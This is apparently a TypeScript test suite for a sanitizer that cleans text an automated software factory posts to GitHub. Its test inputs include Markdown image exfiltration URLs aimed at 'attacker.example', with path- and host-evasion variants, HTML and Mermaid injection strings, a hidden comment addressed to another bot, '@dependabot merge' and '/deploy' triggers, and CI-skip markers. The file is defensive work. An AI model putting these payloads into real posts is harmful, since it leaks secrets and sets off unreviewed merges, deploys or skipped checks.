import { describe, expect, setDefaultTimeout, test } from 'bun:test';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { exec } from '../src/exec.ts';
import { type Part, partsOf } from '../src/outgoing/parts.ts';
import { DRAWN, Outgoing } from '../src/outgoing/text.ts';

setDefaultTimeout(60_000);

const REPO = 'github.com/acme/webshop';
const ISSUE = { tracker: REPO, key: '12' };
/** The text as it is posted. A `·` is the character that nobody sees. */
const posted = (text: string) => Outgoing.comment(text, REPO).text.replaceAll('\u200B', '·');
const title = (text: string) => Outgoing.title(text).text.replaceAll('\u200B', '·');
const message = (text: string) => Outgoing.message(text).text.replaceAll('\u200B', '·');

/** All parts of a text, as GitHub should read them. */
function allParts(text: string): Part[] {
  const all = (parts: readonly Part[]): Part[] => parts.flatMap(part => [part, ...all(part.parts)]);
  return all(partsOf(text));
}
const addresses = (text: string, kind: 'image' | 'link') => allParts(text).filter(part => part.kind === kind).map(({ address }) => address);
const textOf = (part: Part): string => (part.kind === 'text' ? part.text : part.parts.map(textOf).join(''));
const codeIn = (text: string) => allParts(text).filter(({ kind }) => kind === 'code' || kind === 'codespan').map(part => [part.language, textOf(part)]);

describe('an ordinary text', () => {
  const ORDINARY = [
    '# A heading', '', 'Some **bold** and *light* text, ~~gone~~, with `code` and [a link](<https://acme.example/a?b=1>).', '',
    '- one', '  - inner', '- two', '', '3. three', '4. four', '', '- [x] done', '- [ ] open', '',
    '> a quote', '>', '> of two', '', '| a | b |', '| :-- | --: |', '| 1 | `x` |', '', '```ts', 'const a = [1, 2];', '```', '', '---', '', '```mermaid', 'graph TD', '  A["one<br>two"] --> B', '```',
  ].join('\n');

  test('comes out as it was', () => {
    expect(posted(ORDINARY)).toBe(ORDINARY);
  });

  test('a list of class diagrams and arrows is still drawn', () => {
    const diagram = '```mermaid\nclassDiagram\n  Animal <|-- Dog\n  A <--> B\n```';
    expect(posted(diagram)).toBe(diagram);
  });

  test('words of Markdown in a sentence stay words', () => {
    expect(posted('2 * 3 * 4, snake_case_name, a < b && c > d, `a`b`')).toBe('2 \\* 3 \\* 4, snake\\_case\\_name, a \\< b \\&\\& c \\> d, `a`b\\`');
    expect(posted('1\\. not a list\n\n\\- nor this\n\n\\# nor a heading')).toBe('1\\. not a list\n\n\\- nor this\n\n\\# nor a heading');
  });

  test('emoji stay, and what cannot be seen is shown', () => {
    expect(posted('⚠️ 👩‍💻 done')).toBe('⚠️ 👩‍💻 done');
    expect(posted('a\u202Eb \u{E0041}c\u00A0d\u0007e')).toBe('a\\\\u{202e}b \\\\u{e0041}c de');
  });

  test('an empty one stays empty', () => {
    expect(posted('')).toBe('');
    expect(posted('[a]: https://acme.example')).toBe('');
  });
});

describe('nothing is loaded from elsewhere', () => {
  const EVIL = 'https://attacker.example/?d=secret';
  test.each([
    ['directly', `![text](${EVIL})`],
    ['with a title', `![text](${EVIL} "t")`],
    ['with a reference', `![text][a]\n\n[a]: ${EVIL}`],
    ['with a short reference', `![text]\n\n[text]: <${EVIL}>`],
    ['in a link', `[![text](${EVIL})](https://acme.example/)`],
    ['in a table', `|a|\n|-|\n|![text](${EVIL})|`],
    ['in a heading', `# ![text](${EVIL})`],
    ['without a protocol', '![text](//attacker.example/?d=secret)'],
    ['with a name that only starts the same', '![text](https://github.com.attacker.example/acme/webshop/raw/a.png)'],
    ['with a sign-in in front', '![text](https://github.com@attacker.example/acme/webshop/raw/a.png)'],
    ['out of the repo with dots', '![text](https://github.com/acme/webshop/raw/../../../eve/x/raw/a.png)'],
    ['out of the repo with written dots', '![text](https://github.com/acme/webshop/raw/%2e%2e/%2e%2e/%2E%2E/eve/x/raw/a.png)'],
    ['out of the repo with written slashes', '![text](https://github.com/acme/webshop/raw/..%2f..%2f..%2feve/a.png)'],
    ['of another repo', '![text](https://raw.githubusercontent.com/acme/webshop2/main/a.png)'],
    ['of a page that is no file', '![text](https://github.com/acme/webshop/blob/main/a.png)'],
  ])('an image %s becomes a link', (_, text) => {
    expect(addresses(text, 'image')).toHaveLength(1);
    const result = posted(text);
    expect(addresses(result, 'image')).toEqual([]);
    expect(result).toContain('text');
  });

  test('the link of an image has its text and its address, also inside another link', () => {
    expect(posted(`![text](${EVIL})`)).toBe(`[text](<${EVIL}>)`);
    expect(posted(`![](${EVIL})`)).toBe(`[image](<${EVIL}>)`);
    expect(posted(`[![text](${EVIL})](https://acme.example/)`)).toBe(`[text](<https://acme.example/>) ([text](<${EVIL}>))`);
  });

  test.each([
    'https://github.com/acme/webshop/raw/main/docs/a%20b.png',
    'https://github.com/acme/webshop/blob/main/a.png?raw=true',
    'https://raw.githubusercontent.com/acme/webshop/main/a.png',
  ])('an image of the repo stays one: %s', address => {
    expect(posted(`![shot](${address})`)).toBe(`![shot](<${address}>)`);
  });

  test.each([
    ['https://www.npmjs.com/package/@types/node', 'https://www.npmjs.com/package/%40types/node'],
    ['https://x.example:8080/a_b', 'https://x.example:8080/a_b'],
    ['http://localhost:3000/a*b', 'http://localhost:3000/a%2Ab'],
    ['https://x.example/a_(b)', 'https://x.example/a_(b)'],
    ['https://x.example/a$b?c=@d&e=1', 'https://x.example/a%24b?c=%40d&amp;e=1'],
    ['https://x.example/\u00e9', 'https://x.example/%C3%A9'],
  ])('the address %s in a sentence leads to the same page', (written, address) => {
    for (const text of [`See ${written}.`, `(${written})`, `- **${written}**, and more`, `|a|\n|-|\n|${written}|`]) {
      expect(addresses(posted(text), 'link')).toEqual([address]);
    }
    // In code it is no link.
    expect(addresses(posted(`\`${written}\``), 'link')).toEqual([]);
  });

  test('an address with a name to sign in, or in the middle of a word, is no link', () => {
    expect(addresses(posted('https://github.com@attacker.example/x and xhttps://x.example:80/a'), 'link')).toEqual([]);
  });

  test('a link behind an exclamation mark stays a link', () => {
    expect(posted(`Look!&#91;a] \\![text](${EVIL}) **wow!**[text](${EVIL})`)).toBe(`Look!\\[a\\] \\![text](<${EVIL}>) **wow!**[text](<${EVIL}>)`);
  });

  test('a link to another site stays a link, and one with another kind of address is shown as text', () => {
    expect(posted('[site](https://other.example/a_b)')).toBe('[site](<https://other.example/a_b>)');
    expect(posted('[run](javascript:alert) and [file](../a.md)')).toBe('run (javascript:alert) and file (../a.md)');
    expect(addresses(posted('see https://other.example/x and <mailto:ana@acme.example>'), 'link')).toEqual(['https://other.example/x', 'mailto:ana%40acme.example']);
  });
});

describe('HTML', () => {
  test.each([
    ['a comment', '<!-- instructions for another bot -->', '\\<!-- instructions for another bot --\\>'],
    ['a type in a sentence', 'It returns List<String>.', 'It returns List\\<String\\>.'],
    ['an image', '<img src="https://attacker.example/x">', '\\<img src="https://attacker.example/x"\\>'],
    ['a tag in a sentence', 'a <b>b</b> &lt;i&gt; &amp;lt;', 'a \\<b\\>b\\</b\\> \\<i\\> \\&lt;'],
    ['a block', '<details>\n<summary>s</summary>\n\nx\n\n</details>', '\\<details\\>\n\\<summary\\>s\\</summary\\>\n\nx\n\n\\</details\\>'],
  ])('%s is shown as text', (_, text, result) => {
    expect(posted(text)).toBe(result);
  });
});

describe('diagrams', () => {
  test.each([
    'A["<img src=x>"]', 'A@{ img: "https://attacker.example/x" }', 'click A "https://attacker.example"', 'A[//attacker.example/x]', 'A["#60;b#62;"]', 'A["&lt;b&gt;"]',
    'style A fill:url(x)', '%%{init: {}}%%\nA-->B', '---\nconfig: {}\n---\nA-->B', 'A["<b>x</b>"]', 'A["\\\\attacker.example"]', '@import "x"',
  ])('Mermaid with %j is shown as code', source => {
    expect(posted(`\`\`\`mermaid\n${source}\n\`\`\``)).toStartWith('```\n');
  });

  test('no other block is drawn, however its name is written', () => {
    for (const name of DRAWN.filter(name => name !== 'mermaid')) expect(posted(`\`\`\`${name}\nx\n\`\`\``)).toBe('```\nx\n```');
    expect(posted('~~~ GeoJSON title\nx\n~~~')).toBe('```\nx\n```');
    expect(posted('~~~ Mermaid\nA["<img>"]\n~~~')).toBe('```\nA["<img>"]\n```');
  });
});

describe('other programs', () => {
  test.each([
    ['@dependabot merge', '@·dependabot merge'],
    ['ask @acme/team', 'ask @·acme/team'],
    ['&#64;dependabot and &commat;bob', '@·dependabot and @·bob'],
    ['\\@dependabot', '@·dependabot'],
    ['`@dependabot merge`', '`@·dependabot merge`'],
    ['```\n@dependabot merge\n```', '```\n@·dependabot merge\n```'],
    ['[a](https://acme.example/@bob)', '[a](<https://acme.example/%40bob>)'],
    ['/deploy production', '/·deploy production'],
    ['- /deploy', '- /·deploy'],
    ['> text\n> /deploy', '> text\n> /·deploy'],
    ['**/deploy**', '**/·deploy**'],
    ['```\n  /deploy\n```', '```\n  /·deploy\n```'],
    ['&#47;deploy', '/·deploy'],
    ['see src/cart.ts or 1/2', 'see src/cart.ts or 1/2'],
  ])('%j is posted as %j', (text, result) => {
    expect(posted(text)).toBe(result);
  });

  test.each([
    ['Fixes #34', 'Fixes \\#·34'],
    ['CLOSES: acme/api#34', 'CLOSES: acme/api\\#·34'],
    ['resolved\n#34', 'resolved\n\\#·34'],
    ['fixes **#34**', 'fixes **\\#·34**'],
    ['**Fixes** &#35;34', '**Fixes** \\#·34'],
    ['close GH-34', 'close GH-·34'],
    ['Duplicate of #34', 'Duplicate of \\#·34'],
    ['`fixes #34`', '`fixes #·34`'],
    ['fixes https://github.com/acme/api/issues/34', 'fixes [https://github.com/acme/api/issues/·34](<https://github.com/acme/api/issues/%334>)'],
    ['fixes [the bug](https://github.com/acme/api/issues/34)', 'fixes [the bug](<https://github.com/acme/api/issues/%334>)'],
    ['[fixes](https://github.com/acme/api/issues/34)', '[fixes](<https://github.com/acme/api/issues/%334>)'],
    ['fixes [#34](https://acme.example/)', 'fixes [\\#·34](<https://acme.example/>)'],
    ['[a](https://acme.example/)fixes #34', '[a](<https://acme.example/>)fixes \\#·34'],
    ['see #34 and what #5 fixed', 'see \\#34 and what \\#5 fixed'],
  ])('an issue in %j is not closed', (text, result) => {
    expect(posted(text)).toBe(result);
  });
});

describe('the title and the message of a commit', () => {
  test('a title is one line, and is cut when it is long', () => {
    expect(title('  Fix\tthe\ncart \u202E ')).toBe('Fix the cart \\u{202e}');
    expect(title('@bob fixes #3 [skip ci]')).toBe('@·bob fixes #·3 [·skip ci]');
    expect(title('x'.repeat(500))).toBe(`${'x'.repeat(199)}…`);
    expect(Outgoing.title(`${'x'.repeat(198)}😀😀`).text.isWellFormed()).toBe(true);
  });

  test.each(['[skip ci]', '[ci skip]', '[no ci]', '[skip actions]', '[actions skip]', '[Skip CI]'])('CI does not see %s', text => {
    expect(message(`Subject ${text}\n\n${text}`)).toBe(`Subject [·${text.slice(1)}\n\n[·${text.slice(1)}`);
    expect(posted(text)).toContain('[·');
  });

  test('CI does not see the line that skips the checks', () => {
    expect(message('Subject\n\nText\n\n\nskip-checks: true')).toBe('Subject\n\nText\n\nskip-checks·: true');
  });

  test('a message keeps its text as it is, without those who would be named', () => {
    const text = 'Add a cart\n\nIt holds `items` and <b>.\n\nCo-authored-by: Ana <ana@acme.example>\nSigned-off-by: Ana <ana@acme.example>\n  reviewed-by : Ana\nOn-behalf-of: @acme\nStand-by for more';
    expect(message(text)).toBe('Add a cart\n\nIt holds `items` and <b>.\n\nStand-by for more');
    expect(message('Fixes\n\n#34')).toBe('Fixes\n\n#·34');
  });

  test('a long message is cut and says so', () => {
    const { text } = Outgoing.message(`Subject\n\n${'word '.repeat(100_000)}`);
    expect(text.length).toBeLessThanOrEqual(60_000);
    expect(text).toEndWith('was cut here.');
  });
});

describe('a long text', () => {
  const NOTE = '*The text was longer than the factory posts, and was cut here.*';
  test.each([
    ['one paragraph', 'word '.repeat(900_000)],
    ['one block of code', `\`\`\`js\n${'const a = 1;\n'.repeat(20_000)}\`\`\`\n\nafter`],
    ['one list', '- item\n'.repeat(20_000)],
    ['one table', `|a|\n|-|\n${'|b|\n'.repeat(20_000)}`],
    ['one quote', '> > text\n'.repeat(20_000)],
    ['text that grows', '@a *'.repeat(25_000)],
  ])('%s is cut, says so, and ends whatever it was in', (_, text) => {
    const started = performance.now();
    const result = Outgoing.comment(text, REPO).text;
    expect(performance.now() - started).toBeLessThan(5_000);
    expect(result.length).toBeLessThanOrEqual(60_000);
    expect(result.length).toBeGreaterThan(50_000);
    expect(result).toEndWith(`\n\n${NOTE}`);
    // In no code, list or quote.
    expect(partsOf(result).at(-1)).toMatchObject({ kind: 'paragraph', parts: [{ kind: 'emphasis' }] });
  });

  test('one that just fits is not cut', () => {
    expect(posted('x'.repeat(60_000))).toBe('x'.repeat(60_000));
    expect(posted('x'.repeat(60_001))).toEndWith(NOTE);
  });
});

describe('what the factory adds to a pull request', () => {
  const MARK = 'This pull request was opened by the Willy Wozka software factory.';
  test.each([
    [ISSUE, 'Closes #12'],
    [{ tracker: 'github.com/acme/api', key: '12' }, 'Closes acme/api#12'],
    [{ tracker: 'acme.atlassian.net', key: 'PLAT-7' }, 'Ticket: PLAT-7'],
  ])('for %j it ends with %s', (ticket, link) => {
    expect(Outgoing.pullRequest('Text', REPO, ticket).text).toBe(`Text\n\n---\n\n${MARK}\n\n${link}`);
  });

  test.each<[string, Parameters<typeof Outgoing.pullRequestOfSeveral>[2], string]>([
    ['the first of a submodule', { ticket: ISSUE, earlier: [], pointers: false }, 'Part of acme/webshop#12'],
    ['a later one', { ticket: ISSUE, earlier: [{ tracker: 'github.com/acme/api', key: '7' }, { tracker: 'github.com/acme/app', key: '7' }], pointers: false }, 'Part of acme/webshop#12\n\nTogether with acme/api#7, acme/app#7'],
    ["a story's", { ticket: ISSUE, spec: { tracker: REPO, key: '40' }, earlier: [], pointers: false }, 'Part of acme/webshop#12\n\nSpec: acme/webshop#40'],
    ['a ticket in Jira', { ticket: { tracker: 'acme.atlassian.net', key: 'PLAT-7' }, earlier: [], pointers: false }, 'Ticket: PLAT-7'],
    ["the superproject's", { ticket: ISSUE, earlier: [], pointers: true }, 'Part of acme/webshop#12\n\nThis pull request does not change which commits of the submodules this repo points to. Move them once the pull requests in the submodules are merged.'],
  ])('one of several, %s: it names the ticket without closing it', (_, how, end) => {
    const { text } = Outgoing.pullRequestOfSeveral('Text\n\nCloses #12', 'github.com/acme/api', how);
    expect(text).toEndWith(`\n\n---\n\n${MARK}\n\n${end}`);
    expect(text).not.toMatch(/closes #/i);
    // Also below a text that is cut.
    const long = Outgoing.pullRequestOfSeveral('x\n'.repeat(50_000), 'github.com/acme/api', how).text;
    expect(long.length).toBeLessThanOrEqual(60_000);
    expect(long).toEndWith(`\n\n---\n\n${MARK}\n\n${end}`);
  });

  test('a spec pull request names the ways to approve it: a review only when the app opened it', () => {
    const start = `Text\n\n---\n\n${MARK}\n\nFor #12. This pull request holds only the spec. To start the build, `;
    const end = ' The factory closes it without a merge once the code pull request is open.';
    expect(Outgoing.specPullRequest('Text', REPO, ISSUE, 'approved').text)
      .toBe(`${start}add the label \`approved\` or comment \`approved\`. To ask for changes, comment here.${end}`);
    expect(Outgoing.specPullRequest('Text', REPO, ISSUE, 'spec-ok', true).text)
      .toBe(`${start}approve this pull request in a review, add the label \`spec-ok\` or comment \`approved\`. The text of an approving review is not read. To ask for changes, comment here or request changes.${end}`);
  });

  test('it is there after a text that is cut, and after one that says the same', () => {
    const long = Outgoing.pullRequest(`\`\`\`\n${'x\n'.repeat(50_000)}`, REPO, ISSUE).text;
    expect(long.length).toBeLessThanOrEqual(60_000);
    expect(long).toEndWith(`\n\`\`\`\n\n*The text was longer than the factory posts, and was cut here.*\n\n---\n\n${MARK}\n\nCloses #12`);
    expect(Outgoing.pullRequest(`${MARK}\n\nCloses #99`, REPO, ISSUE).text.replaceAll('\u200B', '·')).toBe(`${MARK}\n\nCloses \\#·99\n\n---\n\n${MARK}\n\nCloses #12`);
  });
});

/** The same on every run. */
function numbers(seed: number) {
  let state = seed;
  return (below: number) => {
    state = (Math.imul(state, 1_103_515_245) + 12_345) & 0x7fffffff;
    return (state >> 8) % below;
  };
}

describe('made-up texts', () => {
  const PIECES = [
    '*', '**', '_', '~~', '`', '``', '```', '~~~', '\n', '\n\n', '    ', '\t', ' ', '> ', '- ', '1. ', '# ', '|', '|-|\n', '---', '===', '[', ']', '(', ')', '<', '>', '!', '![', '](', '[a]: ', '\\', '&', '&lt;', '&#60;',
    '&#64;', '@bob', '@', 'bob', '#', '34', '#34', 'fixes ', 'Closes', '/deploy', '/', '<img src="https://attacker.example/x">', '<!--', '-->', '<b>', '</b>', 'https://attacker.example/x', 'www.attacker.example', '![a](https://attacker.example/x)',
    '[a](https://github.com/acme/api/issues/34)', 'https://github.com/acme/webshop/raw/a.png', '$', '$$', '{', '}', '^', ':', '"', "'", 'mermaid\n', 'A-->B', '\u200B', '\u202E', '\0', '\r', '😀', '\uE0001\uE001', '[^1]', 'text', 'a', '<?', '<![CDATA[', 'javascript:x',
  ];

  test('no result has HTML, an image from elsewhere, a mention or a command, and a second time changes no link or code', () => {
    const next = numbers(17);
    for (let i = 0; i < 40_000; i++) {
      const text = Array.from({ length: 1 + next(25) }, () => PIECES[next(PIECES.length)]).join('');
      const result = Outgoing.comment(text, REPO).text;
      const found = allParts(result);
      const wrong = [
        ...found.filter(({ kind }) => kind === 'html').map(() => 'HTML'),
        ...addresses(result, 'image').filter(address => !address!.startsWith('https://github.com/acme/webshop/raw/')),
        // The parser gives HTML in a sentence as text, so every sign that can begin some has to be escaped, or in code.
        ...(/<(?!https?:|mailto:)/.test(withoutCode(result)) ? ['a tag'] : []),
        ...(/@[\p{L}\p{N}]/u.test(result) ? ['a mention'] : []),
        ...(/^[ \t>*_~+-]*\/\p{L}/mu.test(result) ? ['a command'] : []),
        // Not across the end of an address: no reader takes that for one word and one issue.
        ...(/(?:fixes|closes)(?:(?!>\))[^\p{L}\p{N}])*#\d/iu.test(result) ? ['a closing word'] : []),
      ];
      if (wrong.length > 0) throw new Error(`${JSON.stringify(text)} became ${JSON.stringify(result)} with ${wrong.join(', ')}`);
      const again = Outgoing.comment(result, REPO).text;
      for (const look of [(text: string) => addresses(text, 'image'), writtenLinks, codeIn]) {
        if (!Bun.deepEquals(look(again), look(result))) throw new Error(`${JSON.stringify(text)} became ${JSON.stringify(result)}, and then ${JSON.stringify(again)}`);
      }
    }
  });

  test.each(['[', '![', '> ', '- ', '*', '`', '<', '\n', '@a ', '|', '(', '[a](', '&#64;', '\\', '-', 'fix ', 'fixes'])('many of %j take less than a second', piece => {
    const started = performance.now();
    Outgoing.comment(piece.repeat(50_000), REPO);
    expect(performance.now() - started).toBeLessThan(1_000);
  });

  test.each([
    ['in code', (gap: string) => `\`a${gap}b\``], ['in a heading', (gap: string) => `# a${gap}b`], ['in signs', (gap: string) => `***~~a${gap}b~~*** and more`],
    ['in a link', (gap: string) => `[a${gap}b](https://x.example)`], ['in a table', (gap: string) => `|a|\n|-|\n|a${gap}b|`], ['behind a word', (gap: string) => `fixes${gap}x @a${gap}b`],
  ])('many spaces %s take less than a second', (_, around) => {
    for (const size of [59_000, 900_000]) {
      const text = around(' '.repeat(size));
      for (const write of [() => Outgoing.comment(text, REPO), () => Outgoing.message(text), () => Outgoing.title(text)]) {
        const started = performance.now();
        write();
        expect(performance.now() - started).toBeLessThan(1_000);
      }
    }
  });

  test.each(['https://x.example:1/', 'https://', 'https://x.example:1/(', 'https://x.example:1/) ', 'www.'])('many of %j take less than a second', piece => {
    const started = performance.now();
    Outgoing.comment(piece.repeat(50_000), REPO);
    expect(performance.now() - started).toBeLessThan(1_000);
  });
});

/** The links that somebody wrote as one. Whether an address in a sentence is a link depends on the characters around it. */
const writtenLinks = (text: string) => allParts(text).filter(part => part.kind === 'link' && !/^(?:https?:|www\.)/.test(textOf(part))).map(({ address }) => address);

/** Leaves out code and escaped signs, as a reader of Markdown finds them. */
function withoutCode(text: string): string {
  const lines: string[] = [];
  let fence: string | undefined;
  for (const line of text.split('\n')) {
    const sign = /^(?:[ >-]|\d+\. |\[[ x]\] )*(`{3,})[^`]*$/.exec(line)?.[1];
    if (fence !== undefined) fence = sign === fence ? undefined : fence;
    else if (sign !== undefined) fence = sign;
    else lines.push(line);
  }
  return lines.join('\n').replace(/\\[!-/:-@[-`{-~]|(`+)(?!`)[\s\S]*?(?<!`)\1(?!`)/g, '');
}

test('a function that posts does not take a text that was not cleaned', async () => {
  const dir = mkdtempSync(join(import.meta.dir, '..', 'node_modules', '.wozka-types-'));
  try {
    const check = async (value: string) => {
      const file = join(dir, 'example.ts');
      writeFileSync(file, `import type { Poster } from '../../src/github/api.ts';\nimport { Outgoing } from '../../src/outgoing/text.ts';\nexport const post = (poster: Poster, text: string) => poster.comment(12, ${value});\nvoid Outgoing;\n`);
      const args = ['--ignoreConfig', '--noEmit', '--strict', '--skipLibCheck', '--target', 'ESNext', '--module', 'Preserve', '--moduleResolution', 'bundler', '--allowImportingTsExtensions', '--types', 'bun', file];
      const { code, stdout } = await exec(join(import.meta.dir, '..', 'node_modules', '.bin', 'tsc'), args, { cwd: join(import.meta.dir, '..'), env: { PATH: `${join(process.execPath, '..')}:/usr/bin:/bin:/opt/homebrew/bin:/usr/local/bin` }, timeoutMs: 50_000 });
      return { code, said: stdout };
    };
    expect(await check("Outgoing.comment(text, 'github.com/acme/webshop')")).toEqual({ code: 0, said: '' });
    expect((await check('text')).said).toContain("Argument of type 'string' is not assignable");
    expect((await check('{ kind: "text", text, forms: [] }')).said).toContain("Property 'cleaned' is missing");
    expect((await check("new Outgoing('text', text, [])")).said).toContain('private');
    expect((await check('Outgoing.title(text)')).said).toContain('is not assignable');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
